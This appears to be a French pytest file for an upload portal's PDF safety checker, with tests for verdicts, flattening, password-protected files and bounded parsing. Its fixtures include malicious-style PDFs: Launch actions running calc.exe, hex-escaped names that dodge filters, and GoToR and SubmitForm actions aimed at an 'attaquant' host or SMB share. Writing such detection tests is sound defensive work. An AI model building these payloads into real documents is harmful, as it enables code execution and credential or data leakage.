"""PDF actifs au portail public, contrôle de sécurité.

Un PDF qui porte un script, une action de lancement ou un fichier embarqué,
déposé par lien public, s'ouvrirait ensuite dans le lecteur PDF du CGP. Le
portail le refuse (415) ; un PDF ordinaire, même avec une action d'ouverture
« aller à la page 1 » (fréquente chez les assureurs), passe.

Points couverts :
- décodage des échappements `#xx` dans le repli sur octets bruts ;
- un PDF protégé par un mot de passe utilisateur non vide est refusé
  (défaut sécurité) ; un mot de passe vide
  n'est pas une protection réelle et le PDF est inspecté normalement.
- l'analyse tourne dans un sous-processus plafonné en mémoire et en
  temps (bombe zlib possible dès l'ouverture d'un PDF, route publique non
  authentifiée).

Fix round 2 (re-revue, prouvée sous Linux, python:3.12-slim, RLIMIT_AS
512 Mo) :
- D1 : `MemoryError` (bombe zlib sous plafond mémoire) ne doit jamais être
  avalée par un `except Exception` - `verdict_pdf` la laisse remonter.
- D2 : un SEUL passage rend l'un de trois verdicts (`verdict_pdf`,
  `VERDICT_SAIN`/`VERDICT_ACTIF`/`VERDICT_PROTEGE`) - l'ancienne paire
  `pdf_actif`/`pdf_protege` rouvrait le PDF une seconde fois, SANS borne,
  dans le worker de l'API.
- D3 : les tests d'analyse bornée qui dépendaient du temps réel d'une vraie
  bombe (variable selon la machine) sont remplacés par des cibles
  déterministes (`time.sleep`, `os._exit`) pour le mécanisme générique, et
  par un `monkeypatch` de `zlib.decompress` pour la non-absorption de
  `MemoryError`.

Constantes en `PDF_` (et non en capitales nues) : le garde
`tools/test_garde_roster_fictif.py` lit toute paire de mots capitalisés
adjacents comme un nom de personne, et un `True`/`False` juste après une
constante nue en a la forme."""

import hashlib
import os
import struct
import zlib

import pytest
import sqlalchemy as sa
from fastapi.testclient import TestClient
from sqlalchemy.orm import Session as SessionSql

from app.models.reglementaire import PieceDossier
from app.routers import depot
from app.routers.depot import GardeParIp
from tests.socle import ID_UTILISATEUR_DEV
from app.services import lien_depot
from app.services.securite_fichiers import (
    VERDICT_ACTIF,
    VERDICT_ILLISIBLE,
    VERDICT_PROTEGE,
    VERDICT_SAIN,
    PdfRecu,
    _executer_borne,
    inspecter_pdf,
    verdict_pdf,
    verdict_pdf_borne,
)
from tests.factories import make_personne


def _pdf(*objets: str) -> bytes:
    """Un PDF minimal valide : objets numérotés à partir de 1, table xref."""
    sortie = b"%PDF-1.4\n"
    positions = []
    for numero, objet in enumerate(objets, start=1):
        positions.append(len(sortie))
        sortie += f"{numero} 0 obj\n{objet}\nendobj\n".encode()
    xref = len(sortie)
    sortie += f"xref\n0 {len(objets) + 1}\n0000000000 65535 f \n".encode()
    for position in positions:
        sortie += f"{position:010d} 00000 n \n".encode()
    sortie += (
        f"trailer\n<< /Size {len(objets) + 1} /Root 1 0 R >>\n"
        f"startxref\n{xref}\n%%EOF\n"
    ).encode()
    return sortie


PDF_PAGES = (
    "<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
    "<< /Type /Page /Parent 2 0 R /MediaBox [0 0 200 200] >>",
)
PDF_SAIN = _pdf("<< /Type /Catalog /Pages 2 0 R >>", *PDF_PAGES)
PDF_OUVERTURE_PAGE_1 = _pdf(
    "<< /Type /Catalog /Pages 2 0 R /OpenAction [3 0 R /Fit] >>", *PDF_PAGES
)
PDF_JAVASCRIPT = _pdf(
    "<< /Type /Catalog /Pages 2 0 R /OpenAction 4 0 R >>",
    *PDF_PAGES,
    "<< /S /JavaScript /JS (app.alert(1)) >>",
)
PDF_JS_EN_LIGNE = _pdf(
    "<< /Type /Catalog /Pages 2 0 R /OpenAction << /S /JavaScript /JS (x) >> >>",
    *PDF_PAGES,
)
PDF_LANCEMENT_ECHAPPE = _pdf(
    "<< /Type /Catalog /Pages 2 0 R /Open#41ction 4 0 R >>",
    *PDF_PAGES,
    "<< /S /Launch /F (calc.exe) >>",
)
PDF_FICHIER_EMBARQUE = _pdf(
    "<< /Type /Catalog /Pages 2 0 R /Names << /EmbeddedFiles 4 0 R >> >>",
    *PDF_PAGES,
    "<< /Names [] >>",
)

# Les cas de `inspecter_pdf` : une
# action vers un partage réseau, un formulaire envoyé en clair et du
# multimédia sont actifs ; un formulaire à script, un renvoi vers un fichier
# voisin et une destination d'ouverture ne le sont pas.
PDF_GOTOR_PARTAGE_RESEAU = _pdf(
    "<< /Type /Catalog /Pages 2 0 R /OpenAction "
    r"<< /S /GoToR /F (\\\\attaquant\\partage\\x.pdf) /D [0 /Fit] >> >>",
    *PDF_PAGES,
)
PDF_GOTOR_SPEC_SMB = _pdf(
    "<< /Type /Catalog /Pages 2 0 R /OpenAction 4 0 R >>",
    *PDF_PAGES,
    "<< /S /GoToR /F << /Type /Filespec /UF (smb://attaquant/x.pdf) >> /D [0 /Fit] >>",
)
PDF_ENVOI_HTTP = _pdf(
    "<< /Type /Catalog /Pages 2 0 R /OpenAction "
    "<< /S /SubmitForm /F << /FS /URL /F (http://attaquant/x) >> >> >>",
    *PDF_PAGES,
)
PDF_ENVOI_HTTPS = _pdf(
    "<< /Type /Catalog /Pages 2 0 R /OpenAction "
    "<< /S /SubmitForm /F << /FS /URL /F (https://assureur.example/x) >> >> >>",
    *PDF_PAGES,
)
PDF_MULTIMEDIA = _pdf(
    "<< /Type /Catalog /Pages 2 0 R >>",
    *PDF_PAGES,
    "<< /Type /Annot /Subtype /RichMedia /Rect [0 0 10 10] >>",
)
PDF_PIECE_JOINTE = _pdf(
    "<< /Type /Catalog /Pages 2 0 R >>",
    *PDF_PAGES,
    "<< /Type /Annot /Subtype /FileAttachment /Rect [0 0 10 10] >>",
)
PDF_GOTOR_ANNEXE = _pdf(
    "<< /Type /Catalog /Pages 2 0 R /OpenAction "
    "<< /S /GoToR /F (annexe.pdf) /D [0 /Fit] >> >>",
    *PDF_PAGES,
)
PDF_FORMULAIRE_JS = _pdf(
    "<< /Type /Catalog /Pages 2 0 R /AcroForm << /Fields [] /XFA 4 0 R >> "
    r"/OpenAction << /S /JavaScript /JS (this.calculateNow\(\);) >> >>",
    *PDF_PAGES,
    "<< /S /JavaScript /JS (app.alert(1)) >>",
)

# Sans trailer valide (pdfminer ne l'ouvre pas, repli sur
# octets bruts), nom PDF échappé en hexadécimal - #6E = 'n' : « Lau#6Ech »
# décode en « Launch ». Le script, lui, ne rend pas actif :
# « Java#53cript » (JavaScript) sans trailer est seulement illisible.
PDF_LANCEMENT_ECHAPPE_SANS_TRAILER = b"%PDF-1.4\n<< /S /Lau#6Ech /F (calc.exe) >>"
PDF_JAVASCRIPT_ECHAPPE_SANS_TRAILER = b"%PDF-1.4\n<< /S /Java#53cript /#4AS (x) >>"


@pytest.mark.parametrize(
    ("contenu", "attendu"),
    [
        (PDF_SAIN, VERDICT_SAIN),
        (PDF_OUVERTURE_PAGE_1, VERDICT_SAIN),
        (PDF_JAVASCRIPT, VERDICT_SAIN),
        (PDF_JS_EN_LIGNE, VERDICT_SAIN),
        (PDF_FORMULAIRE_JS, VERDICT_SAIN),
        (PDF_GOTOR_ANNEXE, VERDICT_SAIN),
        (PDF_ENVOI_HTTPS, VERDICT_SAIN),
        (PDF_LANCEMENT_ECHAPPE, VERDICT_ACTIF),
        (PDF_FICHIER_EMBARQUE, VERDICT_ACTIF),
        (PDF_GOTOR_PARTAGE_RESEAU, VERDICT_ACTIF),
        (PDF_GOTOR_SPEC_SMB, VERDICT_ACTIF),
        (PDF_ENVOI_HTTP, VERDICT_ACTIF),
        (PDF_MULTIMEDIA, VERDICT_ACTIF),
        (PDF_PIECE_JOINTE, VERDICT_ACTIF),
        (b"%PDF-1.4 un contenu de test", VERDICT_ILLISIBLE),
        (b"%PDF-1.4\n<< /S /JavaScript /JS (x) >>", VERDICT_ILLISIBLE),
        (PDF_JAVASCRIPT_ECHAPPE_SANS_TRAILER, VERDICT_ILLISIBLE),
        (PDF_LANCEMENT_ECHAPPE_SANS_TRAILER, VERDICT_ACTIF),
        (b"%PDF-1.4\n<< /Type /Annot /Subtype /RichMedia >>", VERDICT_ACTIF),
        (rb"%PDF-1.4" b"\n" rb"<< /S /GoToR /F (\\\\hote\\x.pdf) >>", VERDICT_ACTIF),
        (b"%PDF-1.4\n<< /S /SubmitForm /F (http://hote/x) >>", VERDICT_ACTIF),
        (b"%PDF-1.4\n<< /S /GoToR /F (annexe.pdf) >>", VERDICT_ILLISIBLE),
        (b"%PDF-1.4\n<< /EFoo 1 >>", VERDICT_ILLISIBLE),
    ],
)
def test_verdict_pdf(contenu, attendu):
    assert verdict_pdf(contenu) == attendu


def test_les_marqueurs_de_formulaire_sont_releves():
    """Ils ne refusent pas, ils se journalisent ; une
    destination d'ouverture n'en est pas un."""
    verdict, releves = inspecter_pdf(PDF_FORMULAIRE_JS)
    assert verdict == VERDICT_SAIN
    assert {"OpenAction", "JS", "JavaScript", "XFA"} <= releves
    assert inspecter_pdf(PDF_OUVERTURE_PAGE_1) == (VERDICT_SAIN, frozenset())


# Fix round 1 (I2) : PDF chiffrés (Standard Security Handler du PDF
# Reference, révision 2, RC4 40 bits - implémenté à la main, aucune
# dépendance de chiffrement dans le dépôt).
_PAD_RC4 = bytes([
    0x28, 0xBF, 0x4E, 0x5E, 0x4E, 0x75, 0x8A, 0x41,
    0x64, 0x00, 0x4E, 0x56, 0xFF, 0xFA, 0x01, 0x08,
    0x2E, 0x2E, 0x00, 0xB6, 0xD0, 0x68, 0x3E, 0x80,
    0x2F, 0x0C, 0xA9, 0xFE, 0x64, 0x53, 0x69, 0x7A,
])


def _rc4(cle: bytes, donnees: bytes) -> bytes:
    etat = list(range(256))
    j = 0
    for i in range(256):
        j = (j + etat[i] + cle[i % len(cle)]) % 256
        etat[i], etat[j] = etat[j], etat[i]
    sortie = bytearray()
    i = j = 0
    for octet in donnees:
        i = (i + 1) % 256
        j = (j + etat[i]) % 256
        etat[i], etat[j] = etat[j], etat[i]
        sortie.append(octet ^ etat[(etat[i] + etat[j]) % 256])
    return bytes(sortie)


def _pad_rc4(mot_de_passe: bytes) -> bytes:
    return (mot_de_passe + _PAD_RC4)[:32]


def _pdf_protege(mot_de_passe: bytes, *, lancement: bool = False) -> bytes:
    """Un PDF chiffré, mot de passe utilisateur ET propriétaire identiques
    (comme la plupart des outils quand aucun mot de passe propriétaire
    distinct n'est posé - sinon un mot de passe utilisateur vide ouvrirait
    quand même via le mot de passe propriétaire, lui aussi essayé à vide).
    Un mot de passe VIDE laisse pdfminer ouvrir le PDF sans le demander
    (algorithmes 3.2 à 3.4 du PDF Reference)."""
    identifiant = b"0123456789ABCDEF"
    p = -3904
    o = _rc4(hashlib.md5(_pad_rc4(mot_de_passe)).digest()[:5], _pad_rc4(mot_de_passe))
    cle = hashlib.md5(
        _pad_rc4(mot_de_passe) + o + struct.pack("<i", p) + identifiant
    ).digest()[:5]
    u = _rc4(cle, _PAD_RC4)

    objets = ["<< /Type /Catalog /Pages 2 0 R >>", *PDF_PAGES]
    if lancement:
        objets = [
            "<< /Type /Catalog /Pages 2 0 R /OpenAction 4 0 R >>",
            *PDF_PAGES,
            "<< /S /Launch /F (calc.exe) >>",
        ]
    sortie = b"%PDF-1.4\n"
    positions = []
    for numero, objet in enumerate(objets, start=1):
        positions.append(len(sortie))
        sortie += f"{numero} 0 obj\n{objet}\nendobj\n".encode()
    numero_chiffrement = len(objets) + 1
    positions.append(len(sortie))
    dico_chiffrement = (
        f"<< /Filter /Standard /V 1 /R 2 /O <{o.hex()}> /U <{u.hex()}> /P {p} >>"
    )
    sortie += f"{numero_chiffrement} 0 obj\n{dico_chiffrement}\nendobj\n".encode()
    total = len(objets) + 1
    xref = len(sortie)
    sortie += f"xref\n0 {total + 1}\n0000000000 65535 f \n".encode()
    for position in positions:
        sortie += f"{position:010d} 00000 n \n".encode()
    sortie += (
        f"trailer\n<< /Size {total + 1} /Root 1 0 R "
        f"/Encrypt {numero_chiffrement} 0 R "
        f"/ID [<{identifiant.hex()}> <{identifiant.hex()}>] >>\n"
        f"startxref\n{xref}\n%%EOF\n"
    ).encode()
    return sortie


PDF_PROTEGE_MOT_DE_PASSE = _pdf_protege(b"secret")
PDF_PROTEGE_SANS_MOT_DE_PASSE = _pdf_protege(b"")
PDF_PROTEGE_SANS_MOT_DE_PASSE_LANCEMENT = _pdf_protege(b"", lancement=True)


def test_verdict_pdf_protege_par_mot_de_passe_non_vide():
    """Défaut sécurité :
    pdfminer ne peut rien inspecter derrière un mot de passe utilisateur non
    vide -> refusé par défaut."""
    assert verdict_pdf(PDF_PROTEGE_MOT_DE_PASSE) == VERDICT_PROTEGE


def test_verdict_pdf_mot_de_passe_vide_inspecte_normalement():
    assert verdict_pdf(PDF_PROTEGE_SANS_MOT_DE_PASSE) == VERDICT_SAIN
    assert verdict_pdf(PDF_PROTEGE_SANS_MOT_DE_PASSE_LANCEMENT) == VERDICT_ACTIF


# Fix round 2 (D1) : un flux de cross-reference (PDF 1.5+) minimal, valide,
# compressé - juste assez pour que pdfminer atteigne `stream.get_data()`
# (l'appel à `zlib.decompress` monkeypatché ci-dessous). La taille réelle
# décompressée n'importe plus : `zlib.decompress` est remplacé, pas exécuté.
def _pdf_flux_xref_compresse() -> bytes:
    charge = zlib.compress(b"0")
    entete = b"%PDF-1.5\n"
    dico = (
        f"<< /Type /XRef /Size 1 /W [1 1 1] /Filter /FlateDecode "
        f"/Length {len(charge)} >>"
    ).encode()
    objet = b"1 0 obj\n" + dico + b"\nstream\n" + charge + b"\nendstream\nendobj\n"
    position_xref = len(entete)
    return entete + objet + f"startxref\n{position_xref}\n%%EOF\n".encode()


def test_verdict_pdf_memoryerror_nest_pas_avale(monkeypatch):
    """Fix round 2 (D1) : sous plafond mémoire (`RLIMIT_AS`), une bombe zlib
    lève `MemoryError` plutôt que de simplement prendre du temps - mesuré
    sous Linux (python:3.12-slim, RLIMIT_AS 512 Mo) par la re-revue : AVANT
    ce correctif, une bombe de 1 Go rendait `VERDICT_SAIN` en 0,27 s, la
    `MemoryError` avalée par le `except Exception` du repli sur octets
    bruts. Simulée par `monkeypatch` de `zlib.decompress` (déterministe,
    indépendant de la machine et de la taille réelle du flux) plutôt qu'une
    vraie bombe : `verdict_pdf` ne doit PAS l'avaler, elle doit remonter."""

    def _leve_memoryerror(*args, **kwargs):
        raise MemoryError("simulee")

    monkeypatch.setattr(zlib, "decompress", _leve_memoryerror)
    with pytest.raises(MemoryError):
        verdict_pdf(_pdf_flux_xref_compresse())


def test_verdict_pdf_borne_verdict_normal():
    """Le sous-processus ne casse pas le verdict normal (spawn, Queue,
    exitcode)."""
    assert verdict_pdf_borne(PDF_SAIN) == VERDICT_SAIN
    assert verdict_pdf_borne(PDF_LANCEMENT_ECHAPPE) == VERDICT_ACTIF


# Fix round 2 (D3) : le mécanisme générique de `_executer_borne` (timeout,
# code de sortie non nul) est testé avec des cibles déterministes - une
# vraie bombe zlib décompresse en un temps qui dépend de la machine (mesuré
# fix round 1 : 0,68 s sur ce Mac, sans valeur de preuve portable). Cibles
# de MODULE (picklables par `multiprocessing.get_context("spawn")`).
def _cible_dort_deux_secondes(resultat) -> None:
    import time

    time.sleep(2)
    resultat.put("ne_devrait_jamais_etre_lu")


def _cible_ecrit_puis_sort_en_erreur(resultat) -> None:
    """Simule une exception non rattrapée APRÈS un écrit partiel (comme le
    ferait une `MemoryError` levée après un `resultat.put` - D1) : la file
    contient une valeur, mais le code de sortie doit primer, sinon une file
    non vide masquerait un fils mort. Une cible qui n'écrit RIEN avant de
    sortir en erreur donnerait le même None par la file vide (course
    silencieuse avec le thread nourricier de la file, mesurée : `os._exit`
    saute son nettoyage), sans exercer spécifiquement la vérification du
    code de sortie - `close()` + `join_thread()` avant `os._exit` force le
    vidage de la file avant la sortie brutale, pour que le test discrimine
    vraiment cette branche."""
    resultat.put("valeur_qui_ne_doit_jamais_etre_utilisee")
    resultat.close()
    resultat.join_thread()
    os._exit(3)


def test_executer_borne_timeout():
    assert _executer_borne(_cible_dort_deux_secondes, (), delai_secondes=0.5) is None


def test_executer_borne_code_de_sortie_non_nul():
    assert _executer_borne(_cible_ecrit_puis_sort_en_erreur, (), delai_secondes=5) is None


@pytest.fixture(autouse=True)
def garde_ip_vierge(monkeypatch):
    monkeypatch.setattr(depot, "garde_ip", GardeParIp())


@pytest.fixture
def stockage(monkeypatch) -> dict:
    contenus: dict[str, bytes] = {}
    monkeypatch.setattr(
        "app.routers.depot.stockage_documents.enregistrer_piece",
        lambda piece_id, contenu, mime, extension: contenus.update(
            {f"pieces/{piece_id}{extension}": contenu}
        ),
    )
    return contenus


def _deposer(client: TestClient, session: SessionSql, contenu: bytes):
    personne = make_personne(session)
    _, jeton = lien_depot.creer_lien(session, personne.id, cree_par=ID_UTILISATEUR_DEV)
    return client.post(
        f"/api/v1/depot/{jeton}/pieces",
        files={"file": ("releve.pdf", contenu, "application/pdf")},
    )


def _piece_deposee(session: SessionSql) -> PieceDossier:
    return session.execute(
        sa.select(PieceDossier).order_by(PieceDossier.televerse_le.desc()).limit(1)
    ).scalar_one()


def _aplati(contenu: bytes) -> None:
    """Un PDF fait des seules images de ses pages : plus rien d'actif."""
    assert contenu.startswith(b"%PDF-")
    assert b"/Launch" not in contenu
    assert b"/DCTDecode" in contenu
    assert verdict_pdf(contenu) == VERDICT_SAIN


def test_le_portail_aplatit_un_pdf_actif(client_anonyme, session, stockage):
    """L'original
    n'est pas gardé, ses pages en images le sont, avec leur empreinte."""
    reponse = _deposer(client_anonyme, session, PDF_LANCEMENT_ECHAPPE)
    assert reponse.status_code == 201, reponse.text
    (stocke,) = stockage.values()
    _aplati(stocke)
    piece = _piece_deposee(session)
    assert piece.sha256 == hashlib.sha256(stocke).hexdigest()
    assert piece.taille_octets == len(stocke)
    assert piece.mime == "application/pdf"


def test_le_portail_garde_tel_quel_un_formulaire_a_script(client_anonyme, session, stockage):
    """Un formulaire d'assureur peut porter du JavaScript : il n'est ni refusé
    ni converti."""
    reponse = _deposer(client_anonyme, session, PDF_JAVASCRIPT)
    assert reponse.status_code == 201, reponse.text
    assert list(stockage.values()) == [PDF_JAVASCRIPT]


def test_le_portail_refuse_un_pdf_actif_qui_ne_s_aplatit_pas(
    client_anonyme, session, stockage, monkeypatch
):
    monkeypatch.setattr(
        "app.services.securite_fichiers.aplatir_pdf_borne", lambda contenu: None
    )
    reponse = _deposer(client_anonyme, session, PDF_LANCEMENT_ECHAPPE)
    assert reponse.status_code == 415
    assert reponse.json() == {
        "code": "pdf_actif_refuse",
        "message": "Ce PDF embarque un programme ou un fichier, et ne peut pas "
        "être accepté. Enregistrez-le de nouveau en PDF (Imprimer, puis "
        "Enregistrer au format PDF) et déposez cette copie.",
    }
    assert stockage == {}


def test_le_portail_accepte_un_pdf_ordinaire(client_anonyme, session, stockage):
    assert _deposer(client_anonyme, session, PDF_OUVERTURE_PAGE_1).status_code == 201


def test_le_portail_refuse_un_pdf_protege(client_anonyme, session, stockage):
    """Fix round 1 (I2)."""
    reponse = _deposer(client_anonyme, session, PDF_PROTEGE_MOT_DE_PASSE)
    assert reponse.status_code == 415
    assert reponse.json() == {
        "code": "pdf_protege_refuse",
        "message": "Ce PDF est protégé par un mot de passe : déposez-le "
        "sans protection.",
    }
    assert stockage == {}


def test_le_portail_accepte_un_pdf_protege_sans_mot_de_passe(client_anonyme, session, stockage):
    """Fix round 1 (I2) : mot de passe vide, ce n'est pas une protection
    réelle."""
    reponse = _deposer(client_anonyme, session, PDF_PROTEGE_SANS_MOT_DE_PASSE)
    assert reponse.status_code == 201


def test_le_portail_aplatit_un_pdf_protege_sans_mot_de_passe_avec_lancement(
    client_anonyme, session, stockage
):
    """Mot de passe vide -> inspecté normalement, et celui-ci lance un
    programme : aplati."""
    reponse = _deposer(client_anonyme, session, PDF_PROTEGE_SANS_MOT_DE_PASSE_LANCEMENT)
    assert reponse.status_code == 201, reponse.text
    (stocke,) = stockage.values()
    _aplati(stocke)


def test_le_portail_refuse_un_pdf_illisible(client_anonyme, session, stockage, monkeypatch):
    """Fix round 1 (I3) : `verdict_pdf_borne` a rendu None (timeout, mémoire
    ou sous-processus mort, dont une `MemoryError` non avalée depuis le fix
    round 2, D1) -> refus par prudence, jamais une acceptation. Monkeypatché
    plutôt que rejoué avec une vraie bombe : le mécanisme est déjà prouvé
    par `test_verdict_pdf_memoryerror_nest_pas_avale` et
    `test_executer_borne_timeout`/`test_executer_borne_code_de_sortie_non_
    nul`, ce test-ci vérifie seulement le branchement du routeur."""
    monkeypatch.setattr(depot, "recevoir_pdf_borne", lambda contenu: PdfRecu(None, None))
    reponse = _deposer(client_anonyme, session, PDF_SAIN)
    assert reponse.status_code == 415
    assert reponse.json() == {
        "code": "pdf_illisible_refuse",
        "message": "Ce PDF n'a pas pu être vérifié : déposez un PDF standard.",
    }
    assert stockage == {}


def test_le_portail_refuse_un_pdf_tronque(client_anonyme, session, stockage):
    """Un PDF coupé à 120 octets (`pdfinfo` : « Couldn't find trailer
    dictionary ») ne doit pas rendre 201 « bien reçue » : la pièce
    arriverait au conseiller sans s'ouvrir."""
    reponse = _deposer(client_anonyme, session, PDF_OUVERTURE_PAGE_1[:120])
    assert reponse.status_code == 415
    corps = reponse.json()
    assert corps["code"] == "pdf_illisible_refuse"
    assert "ne s'ouvre pas" in corps["message"]
    assert "Enregistrez-le de nouveau en PDF" in corps["message"]
    assert stockage == {}
